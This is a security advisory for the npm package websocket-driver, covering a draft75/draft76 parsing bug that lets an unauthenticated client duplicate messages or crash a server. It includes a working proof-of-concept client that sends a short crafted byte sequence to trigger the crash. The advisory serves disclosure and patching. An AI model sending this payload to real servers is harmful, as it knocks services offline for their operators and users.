---
id: "ghsa-v36f-rjg3-3v46"
title: "GHSA-v36f-rjg3-3v46: websocket-driver: Message corruption and denial of service triggered by crafted client message"
aliases:
  - "GHSA-v36f-rjg3-3v46"
  - "CVE-2026-140004"
order: 79738798
ghsa:
  id: "GHSA-v36f-rjg3-3v46"
  severity: "CRITICAL"
  published: "2026-12-01T18:20:33Z"
  modified: "2026-12-01T18:20:33Z"
  ecosystems:
    - "npm"
  packages:
    - "websocket-driver"
  cwes:
    - "CWE-248"
    - "CWE-456"
---

# GHSA-v36f-rjg3-3v46: websocket-driver: Message corruption and denial of service triggered by crafted client message

| Field | Value |
| --- | --- |
| Advisory | GHSA-v36f-rjg3-3v46 |
| Aliases | CVE-2026-140004 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` |
| Weaknesses | [CWE-248](https://cwe.mitre.org/data/definitions/248.html), [CWE-456](https://cwe.mitre.org/data/definitions/456.html) |
| Published | 2026-12-01T18:20:33Z |
| Modified | 2026-12-01T18:20:33Z |
| Reviewed by GitHub | 2026-12-01T18:20:33Z |
| Published by NVD | 2026-11-30T22:17:29Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | websocket-driver | introduced 0, fixed 0.8.0 |  |

## Details

##### Summary

An unauthenticated remote client can trigger message corruption and denial of service by starting a draft75 or draft76 WebSocket connection and sending a brief sequence of bytes. The byte sequence is parsed incorrectly and can lead to duplicate messages or server crash.

##### Details

The `websocket-driver` library supports earlier versions of the WebSocket protocol from before the RFC was standardised, particularly the `draft75` and `draft76` versions. There is a bug in the parsing of messages in these versions that can lead to the server duplicating received messages or crashing when a client sends a specific sequence of bytes over a connection being handled by this parser. No special conditions are required and the input message that triggers this behaviour is very short, so an attacker can easily crash a remote server.

To mitigate this, the parser bug has been fixed, and support for draft protocol versions has been disabled by default. Servers wanting to continue to support these versions need to pass the option `allowDrafts: true` when creating a driver instance.

##### Proof of concept

Given a server using `websocket-driver` to handle WebSocket connections:

```js
const net = require('net')
const ws = require('websocket-driver')

let server = net.createServer((conn) => {
  let driver = ws.server()

  driver.on('connect', () => {
    if (ws.isWebSocket(driver)) driver.start()
  })

  driver.on('close', () => conn.end())
  conn.pipe(driver.io).pipe(conn)

  driver.on('message', (msg) => console.log(msg.data))
})

server.listen(8000)
```

A client can connect and send a set of headers that will pass as a draft75 handshake, followed by two message frames:

```js
const net = require('net')

let tcp = net.connect(8000, '127.0.0.1')

tcp.on('connect', () => {
  tcp.write([
    'GET / HTTP/1.1',
    'Host: 127.0.0.1:8000',
    'Connection: upgrade',
    'Upgrade: websocket',
    '', ''
  ].join('\r\n'))

  tcp.write(Buffer.from([0x00, 0x48, 0x69, 0xff]))
  tcp.write(Buffer.from([0x80, 0x01, 0xff]))
})
```

This client will cause the server to emit the message `Hi` twice when it was only sent once. If the first frame is omitted and the client sends only `80 01 ff`, then the server crashes.

After upgrading to a patched version, both these situations are handled correctly if `allowDrafts: true` is set. If it is not set then the connection is rejected as a bad request.

##### Impact

Users running a server using `websocket-driver` to handle WebSocket connections are vulnerable to denial of service triggered by a single frame sent by an unauthenticated client. The only known mitigation is to upgrade to a patched release.

## References

- WEB: <https://github.com/faye/websocket-driver-node/security/advisories/GHSA-v36f-rjg3-3v46>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140004>
- WEB: <https://github.com/faye/websocket-driver-node/commit/f9f657c823ff826dc4bccda4c603ee076c089bd7>
- PACKAGE: <https://github.com/faye/websocket-driver-node>
